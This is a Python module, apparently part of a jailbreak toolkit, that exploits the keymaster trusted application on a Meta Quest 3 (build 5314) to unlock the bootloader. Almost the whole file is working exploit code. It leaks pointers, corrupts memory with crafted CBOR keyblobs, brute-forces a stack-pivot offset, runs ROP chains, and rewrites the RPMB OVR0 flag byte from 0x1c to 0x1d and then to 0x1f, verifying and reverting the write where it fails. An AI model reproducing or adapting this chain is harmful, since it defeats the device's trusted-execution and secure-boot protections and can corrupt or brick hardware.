"""Keymaster64 ROP unlock stage for Meta Quest 3 (build 5314).

Performs the proven stage-0 pivot against the live keymaster64 TA via the
cc_passthrough daemon and updates RPMB OVR0 unlock flags:

    0x1c (locked) -> 0x1d (bootloader unlocked) -> 0x1f (critical unlocked)

All heavy lifting (CBOR request building, ROP chain composition, ELF layouts)
lives in the bundled ``tw/`` modules, which are build-locked to Quest 3 5314.
This module deliberately does not import the original live test scripts.
"""
import os
import socket
import struct
import sys
import time

PORT = 39527
RSP_SZ = 0x4000

_TW_DIR = None
_KM_IMG = None
_KM_SEGS = None


def init_tw(tw_dir):
    global _TW_DIR, _KM_IMG, _KM_SEGS
    if _TW_DIR != tw_dir:
        _KM_IMG = None
        _KM_SEGS = None
    _TW_DIR = tw_dir
    os.environ['Q3_TW_DIR'] = tw_dir
    if tw_dir not in sys.path:
        sys.path.insert(0, tw_dir)


def _tw():
    if _TW_DIR is None:
        raise RuntimeError('init_tw() was not called')
    return _TW_DIR


def km_file_va(va, n):
    """Read ``n`` bytes of keymaster_b.img at virtual address ``va``."""
    global _KM_IMG, _KM_SEGS
    if _KM_IMG is None:
        import lief
        path = os.path.join(_tw(), 'bootchain_5314', 'keymaster_b.img')
        with open(path, 'rb') as f:
            _KM_IMG = f.read()
        elf = lief.parse(path)
        _KM_SEGS = [(s.virtual_address, s.file_offset, s.physical_size)
                    for s in elf.segments if s.type == lief.ELF.Segment.TYPE.LOAD]
    for v, o, sz in _KM_SEGS:
        if v <= va < v + sz:
            off = o + (va - v)
            return _KM_IMG[off:off + n]
    raise ValueError('km_file_va: unmapped address %#x' % va)


class TcpIkm:
    """Client for the on-device cc_passthrough keymaster bridge (loopback TCP)."""

    def __init__(self, port=PORT, timeout=30):
        self.port = port
        self.s = socket.create_connection(('127.0.0.1', port), timeout=15)
        self.s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self.s.settimeout(timeout)
        try:
            hello = self._r_exact(8)
            if hello != struct.pack('<II', 0x4b4d4252, 1):
                raise RuntimeError('bad cc_passthrough hello: %s' % hello.hex())
        except Exception:
            self.close()
            raise

    def close(self):
        try:
            self.s.close()
        except Exception:
            pass

    def _r_exact(self, n):
        b = b''
        while len(b) < n:
            c = self.s.recv(n - len(b))
            if not c:
                raise RuntimeError('TCP EOF')
            b += c
        return b

    def raw_req(self, cmd_id, body, rsp_size):
        self.s.sendall(struct.pack('<IIII', cmd_id, len(body), rsp_size, rsp_size) + body)
        oh = self._r_exact(16)
        sr, st, bl, rsz = struct.unpack('<IIII', oh)
        max_rsz = max(rsp_size, 0x100000)
        if rsz > max_rsz:
            raise RuntimeError('cc_passthrough returned implausible response size %#x (max %#x)' % (rsz, max_rsz))
        rsp = self._r_exact(rsz)
        return sr, st, bl, rsp

    def op1_leak(self):
        sr, st, bl, rsp = self.raw_req(0xFFFFFFFD, b'', 0x200)
        if not (sr == 0 and st == 0 and bl == 256):
            raise RuntimeError('op1_leak failed: sr=%d st=%#x bl=%d' % (sr, st, bl))
        return rsp[8:8 + 256]

    def rc(self, cmd_id, body, rsp_size=0x8000):
        sr, st, bl, rsp = self.raw_req(cmd_id, body, rsp_size)
        return {
            'ret': sr & 0xffffffff, 'status': st, 'blen': bl,
            'rbody': rsp[8:8 + min(bl, 0xff8)], 'rsp_bytes': rsp,
        }


def health(tcp):
    try:
        sr, st, _, _ = tcp.raw_req(0x200, b'\xa0', 0x100)
        lb = tcp.op1_leak()
        return sr == 0 and st == 0 and len(lb) == 256
    except Exception:
        return False


def fresh_kb(tcp):
    """Request a fresh template keyblob (cmd 0x2108) for ROP staging."""
    from km_exp import cbor_uint, cbor_map
    import bb_exploit as bb
    params = bb.GCM_PARAMS
    body = cbor_map([(cbor_uint(0x16), cbor_uint(len(params)))] +
                    [(cbor_uint(t), cbor_uint(v)) for t, v in params])
    r = tcp.rc(0x2108, body, 0x8000)
    if r['status'] != 0:
        raise RuntimeError('template genKey (0x2108) failed: status=%#x' % r['status'])
    return r['rbody']


def get_leak(tcp, expect=None):
    """Leak keymaster/command-manager pointers and cross-check invariants."""
    lb = tcp.op1_leak()
    if len(lb) != 256:
        raise RuntimeError('op1 leak returned %d bytes' % len(lb))
    q = struct.unpack('<32Q', lb)
    cm_base = q[15] - 0x30c14
    m_x29 = q[14]
    srv = q[19]
    if not (q[16] == srv + 0x38 and q[17] == cm_base + 0x309c8):
        raise RuntimeError('op1 cross-check failed (unexpected keymaster build?)')
    if expect is not None and (cm_base != expect['cm_base'] or srv != expect['srv']):
        raise RuntimeError('keymaster boot state changed (cm_base/srv mismatch)')
    q_leak = { 'S_after': m_x29 - 0xf0, 'M_x29': m_x29, 'x20': q[18], 'x21': q[17], 'x22': q[16] }
    return {'cm_base': cm_base, 'srv': srv, 'S_after': m_x29 - 0xf0,
            'M_x29': m_x29, 'q_leak': q_leak}


def do_stage0(tcp, log=print):
    """Probe the command-manager stack to find P0/P1 and the keymaster base."""
    from km_exp import cbor_uint, cbor_map, cbor_bstr, make_int_arr_cbor
    from lq_stage0_chain import make_stage0_inb_with_body
    from cborraw import arr_items_raw, map_pairs_raw, bstr_payload, cbor_arr_raw, cbor_map_raw

    TOTAL_INB = 0x2800
    OBJ_OFF = 0x600
    FRAME_SRC_OFF = 0x1000
    CHAIN_OFF = 0x1800
    RSP_SZ_0 = 0x800

    info = get_leak(tcp)
    cm_base, srv, s_after, q_leak = info['cm_base'], info['srv'], info['S_after'], info['q_leak']
    log('[*] keymaster leak: cm_base=%#x srv=%#x S_after=%#x' % (cm_base, srv, s_after))
    if cm_base < 0x10000 or srv < 0x10000:
        raise RuntimeError('implausible keymaster leak (%#x/%#x) - unsupported build?' % (cm_base, srv))

    sr, st, _, _ = tcp.raw_req(0x200, b'\xa0', 0x100)
    if sr != 0 or st != 0:
        raise RuntimeError('keymaster sanity request failed: sr=%d st=%#x' % (sr, st))

    kb = fresh_kb(tcp)
    kb_items = list(arr_items_raw(kb))
    chars = bstr_payload(kb_items[3])
    cm = map_pairs_raw(chars)
    tee_raw = next(v for k, _, v in cm if k == 1)
    sw_raw = next(v for k, _, v in cm if k == 0)
    base_tee_pairs = []
    for kv, kr, vb in map_pairs_raw(tee_raw):
        if isinstance(kv, int) and kv in (0x20000001, 0x200000cb):
            continue
        if kv == 0x10000002:
            vb = cbor_uint(0x999)
        base_tee_pairs.append((kr, vb))

    def make_cb_for(p0):
        obj = p0 + OBJ_OFF
        v = obj ^ 0x38fd256eca764b19
        c = (0x2f8 - 0x200) // 4
        arr_a = make_int_arr_cbor([0] * 6 + [130, c & 0xffffffff, (c >> 32) & 0xffffffff])
        arr_b = make_int_arr_cbor([v & 0xffffffff, (v >> 32) & 0xffffffff])
        tp = list(base_tee_pairs)
        tp.append((cbor_uint(0x20000001), arr_a))
        tp.append((cbor_uint(0x200000cb), arr_b))
        new_chars = cbor_map_raw([(cbor_uint(1), cbor_map_raw(tp)), (cbor_uint(0), sw_raw)])
        its = list(kb_items)
        its[3] = cbor_bstr(new_chars)
        return cbor_map([(cbor_uint(0x17), cbor_bstr(cbor_arr_raw(its)))])

    deltas = [0x170]
    for r in range(0x10, 0x12000, 0x10):
        deltas.append(0x170 + r)
        deltas.append(0x170 - r)
    deltas = [d for d in deltas if srv + d + OBJ_OFF >= srv - 0x1000]
    seen = set()
    dlist = []
    for d in deltas:
        if d not in seen:
            seen.add(d)
            dlist.append(d)

    log('[*] probing keymaster stage-0 pivot (%d candidate offsets)...' % len(dlist))
    t0 = time.time()
    for idx, d in enumerate(dlist):
        p0_c = srv + d
        p1_c = (p0_c + TOTAL_INB + 7) & ~7
        cb = make_cb_for(p0_c)
        try:
            inb, _ = make_stage0_inb_with_body(cb, p0_c, p1_c, srv, q_leak, cm_base,
                                               total_inb_len=TOTAL_INB, obj_off=OBJ_OFF,
                                               chain_off=CHAIN_OFF, frame_src_off=FRAME_SRC_OFF)
        except Exception as e:
            log('    candidate %#x could not be composed (%s); skipping' % (d, e))
            continue
        sr, st, _, rsp = tcp.raw_req(0x2109, inb[4:], RSP_SZ_0)
        if sr != 0:
            raise RuntimeError('stage-0 probe aborted at idx=%d (P0=%#x): sr=%#x st=%#x'
                               % (idx, p0_c, sr & 0xffffffff, st))
        if len(rsp) >= 0x500:
            chunk = rsp[0x400:0x500]
            if chunk != b'\x00' * 0x100:
                fn = struct.unpack_from('<Q', chunk, 0x20)[0]
                d0g = struct.unpack_from('<Q', chunk, 0x30)[0]
                d1g = struct.unpack_from('<Q', chunk, 0x40)[0]
                if (fn & 0xfff) == 0xb9c and d0g == p0_c:
                    km_base = fn - 0x2b9c
                    hit = {'P0': p0_c, 'P1': d1g, 'km_base': km_base,
                           'cm_base': cm_base, 'srv': srv}
                    if not health(tcp):
                        raise RuntimeError('keymaster unhealthy after stage-0 pivot')
                    log('[+] stage-0 pivot confirmed: km_base=%#x P0=%#x P1=%#x (probe #%d, %.1fs)'
                        % (km_base, p0_c, d1g, idx + 1, time.time() - t0))
                    return hit
        if idx > 0 and idx % 200 == 0:
            log('    ... probed %d/%d candidates (%.1fs)' % (idx, len(dlist), time.time() - t0))
    raise RuntimeError('stage-0 pivot failed: no candidate matched (%.1fs)' % (time.time() - t0))


def perform_ovr_write(tcp, hit, kind, dump_fn, log=print):
    """Run the read-only ROP cross-check and, if needed, one OVR0 write.

    ``kind`` is ``'normal'`` (0x1c -> 0x1d) or ``'critical'`` (0x1d -> 0x1f).
    ``dump_fn`` returns a fresh 2 MB EL1 RPMB dump.
    """
    from ovr_rop_chains import build_ovr_inb, RSP_SZ as OVR_RSP_SZ

    if kind not in ('normal', 'critical'):
        raise ValueError(kind)
    p0, p1, km_base = hit['P0'], hit['P1'], hit['km_base']
    cm_base, srv = hit['cm_base'], hit['srv']
    info = get_leak(tcp, expect=hit)
    s_after, q_leak = info['S_after'], info['q_leak']

    rpmb_pre = dump_fn()
    if len(rpmb_pre) != 2097152:
        raise RuntimeError('bad RPMB dump size %d' % len(rpmb_pre))
    if rpmb_pre[0x1800:0x1804] != b'OVR0':
        raise RuntimeError('RPMB OVR0 magic missing (%r)' % rpmb_pre[0x1800:0x1804])
    flags_pre = struct.unpack_from('<I', rpmb_pre, 0x1808)[0]
    log('[*] EL1 RPMB dump before %s phase: flags=%#x' % (kind, flags_pre))

    # --- read-only ROP: verify code bytes, storage, server state and BTMK ---
    kb1 = fresh_kb(tcp)
    inb_r, _ = build_ovr_inb('read', kb1, p0, p1, srv, km_base, cm_base, s_after,
                             q_leak=q_leak, exit_mode='mink')
    sr, st, _, rsp_r = tcp.raw_req(0x2109, bytes(inb_r[4:]), OVR_RSP_SZ)
    if sr != 0:
        raise RuntimeError('OVR read-only ROP failed: sr=%#x st=%#x' % (sr, st))
    if len(rsp_r) < 0x2400:
        raise RuntimeError('OVR read-only ROP returned truncated response (%d bytes, need >= %d)'
                           % (len(rsp_r), 0x2400))
    code_acbc = rsp_r[0x40:0x50]
    code_ad54 = rsp_r[0x50:0x60]
    acbc_ok = code_acbc == km_file_va(0x1acbc, 16)
    ad54_ok = code_ad54 == km_file_va(0x1ad54, 16)
    stor = rsp_r[0x60:0x80]
    sflag = stor[0]
    h_bd0, h_bd8 = struct.unpack_from('<QQ', stor, 8)
    srv_hdr = rsp_r[0x80:0xe0]
    d0_now = struct.unpack_from('<Q', srv_hdr, 0x30)[0]
    d1_now = struct.unpack_from('<Q', srv_hdr, 0x40)[0]
    fn_now = struct.unpack_from('<Q', srv_hdr, 0x20)[0]
    w0_rd_pre = struct.unpack_from('<I', rsp_r, 0x30)[0]
    btmk_pre_rop = rsp_r[0x400:0x2400]

    if not (acbc_ok and ad54_ok):
        raise RuntimeError('OVR read-only ROP code check failed (acbc=%s ad54=%s)' % (acbc_ok, ad54_ok))
    if not (sflag != 0 and h_bd0 != 0 and h_bd8 != 0):
        raise RuntimeError('OVR read-only ROP storage check failed')
    if not (d0_now == p0 and d1_now == p1 and fn_now == km_base + 0x2b9c):
        raise RuntimeError('keymaster server state mismatch (d0=%#x d1=%#x fn=%#x)'
                           % (d0_now, d1_now, fn_now))
    if w0_rd_pre != 0:
        raise RuntimeError('OVR read-only ROP returned w0=%#x' % w0_rd_pre)
    if btmk_pre_rop != rpmb_pre[0x1800:0x3800]:
        raise RuntimeError('ROP BTMK readback differs from independent EL1 RPMB dump')

    sector0_orig = bytes(btmk_pre_rop[:0x200])
    magic = sector0_orig[:4]
    ovr_len = struct.unpack_from('<I', sector0_orig, 4)[0]
    flags = struct.unpack_from('<I', sector0_orig, 8)[0]
    nonzero_idx = sorted(i for i, b in enumerate(sector0_orig) if b != 0)
    if magic != b'OVR0' or ovr_len != 0xA28:
        raise RuntimeError('unexpected OVR0 header: magic=%r len=%#x' % (magic, ovr_len))
    if not set(nonzero_idx).issubset({0, 1, 2, 3, 4, 5, 8}):
        raise RuntimeError('unexpected non-zero bytes in OVR0 sector: %s' % nonzero_idx[:20])
    if flags != flags_pre:
        raise RuntimeError('EL1/ROP flags mismatch (%#x vs %#x)' % (flags_pre, flags))
    if not health(tcp):
        raise RuntimeError('keymaster unhealthy after read-only ROP')

    if kind == 'normal':
        if flags & 1:
            log('[=] RPMB OVR0 already has bit 0 set (flags=%#x) - skipping normal unlock write.' % flags)
            return {'skipped': True, 'flags': flags}
        if flags != 0x1c:
            raise RuntimeError('unexpected OVR0 flags %#x (expected 0x1c) - refusing to write' % flags)
        target = 0x1d
    else:
        if flags & 2:
            log('[=] RPMB OVR0 already has bit 1 set (flags=%#x) - skipping critical unlock write.' % flags)
            return {'skipped': True, 'flags': flags}
        if flags != 0x1d:
            raise RuntimeError('unexpected OVR0 flags %#x (expected 0x1d) - refusing to write' % flags)
        target = flags | 0x02

    sector_new = bytearray(sector0_orig)
    sector_new[8] = target
    sector_new = bytes(sector_new)
    if [i for i in range(0x200) if sector_new[i] != sector0_orig[i]] != [8]:
        raise RuntimeError('internal error: planned write touches more than byte 8')

    kb2 = fresh_kb(tcp)
    inb_w, _ = build_ovr_inb('write', kb2, p0, p1, srv, km_base, cm_base, s_after,
                             q_leak=q_leak, sector_new=sector_new, sector_orig=sector0_orig,
                             exit_mode='mink')
    log('[*] sending RPMB OVR0 %s ROP write: flags byte %#x -> %#x...'
        % (kind, sector0_orig[8], target))
    srw, stw, _, rsp_w = tcp.raw_req(0x2109, bytes(inb_w[4:]), OVR_RSP_SZ)

    rsp_w_ok = len(rsp_w) >= 0x2400
    w0_wr = struct.unpack_from('<I', rsp_w, 0x30)[0] if len(rsp_w) >= 0x34 else 0xffffffff
    w0_rb = struct.unpack_from('<I', rsp_w, 0x38)[0] if len(rsp_w) >= 0x3c else 0xffffffff
    rb_w = rsp_w[0x400:0x2400] if rsp_w_ok else b''
    rop_diffs = [i for i in range(0x2000) if rb_w[i] != btmk_pre_rop[i]] if rsp_w_ok else []
    srv_after_ok = (len(rsp_w) >= 0xe0 and rsp_w[0x80:0xe0] == srv_hdr)

    h_after = health(tcp)
    rpmb_post = dump_fn()
    el1_slice = rpmb_post[0x1800:0x3800]
    el1_diffs = [i for i in range(0x2000) if el1_slice[i] != rpmb_pre[0x1800 + i]]
    el1_matches_rb = (rsp_w_ok and el1_slice == rb_w)
    el1_flags_post = struct.unpack_from('<I', rpmb_post, 0x1808)[0]

    ok_write = (srw == 0 and rsp_w_ok and w0_wr == 0 and w0_rb == 0 and h_after and
                rop_diffs == [8] and rb_w[8] == target and
                el1_diffs == [8] and el1_flags_post == target and
                el1_matches_rb and srv_after_ok)
    log('    write result: sr=%#x st=%#x rsz=%d w0_wr=%#x w0_rb=%#x rop_diffs=%s el1_diffs=%s '
        'el1==rop:%s srv_ok:%s health:%s el1_flags=%#x'
        % (srw, stw, len(rsp_w), w0_wr, w0_rb, rop_diffs[:8], el1_diffs[:8],
           el1_matches_rb, srv_after_ok, h_after, el1_flags_post))

    if not ok_write:
        if not el1_diffs:
            log('[!] write verification failed, but EL1 RPMB dump is unchanged - skipping revert write.')
        elif h_after:
            log('[!] write verification failed - keymaster is healthy, reverting OVR0 sector to pre-write bytes...')
            try:
                rev_info = get_leak(tcp, expect=hit)
                kb3 = fresh_kb(tcp)
                inb_rev, _ = build_ovr_inb('write', kb3, p0, p1, srv, km_base, cm_base,
                                           rev_info['S_after'], q_leak=rev_info['q_leak'],
                                           sector_new=sector0_orig, sector_orig=sector0_orig,
                                           exit_mode='mink')
                srr, _, _, rsp_rev = tcp.raw_req(0x2109, bytes(inb_rev[4:]), OVR_RSP_SZ)
                w0_rev = struct.unpack_from('<I', rsp_rev, 0x30)[0] if len(rsp_rev) >= 0x34 else 0xffffffff
                rb_rev = rsp_rev[0x400:0x2400] if len(rsp_rev) >= 0x2400 else b''
                h_rev = health(tcp)
                rpmb_rev = dump_fn()
                rev_el1_ok = (rpmb_rev[0x1800:0x3800] == rpmb_pre[0x1800:0x3800])
                rev_rop_ok = (len(rb_rev) == 0x2000 and rb_rev == btmk_pre_rop)
                log('    revert: sr=%#x rsz=%d w0=%#x rop_restored=%s el1_restored=%s health=%s'
                    % (srr, len(rsp_rev), w0_rev, rev_rop_ok, rev_el1_ok, h_rev))
            except Exception as e:
                log('[!] revert attempt raised: %s' % e)
        raise RuntimeError('RPMB OVR0 %s write failed verification' % kind)

    log('[+] RPMB OVR0 %s write verified on both ROP readback and EL1 RPMB dump: '
        'byte 8 = %#x, all other bytes of BTMK[0:0x2000] unchanged.' % (kind, target))
    return {'skipped': False, 'flags': target, 'ok': True}
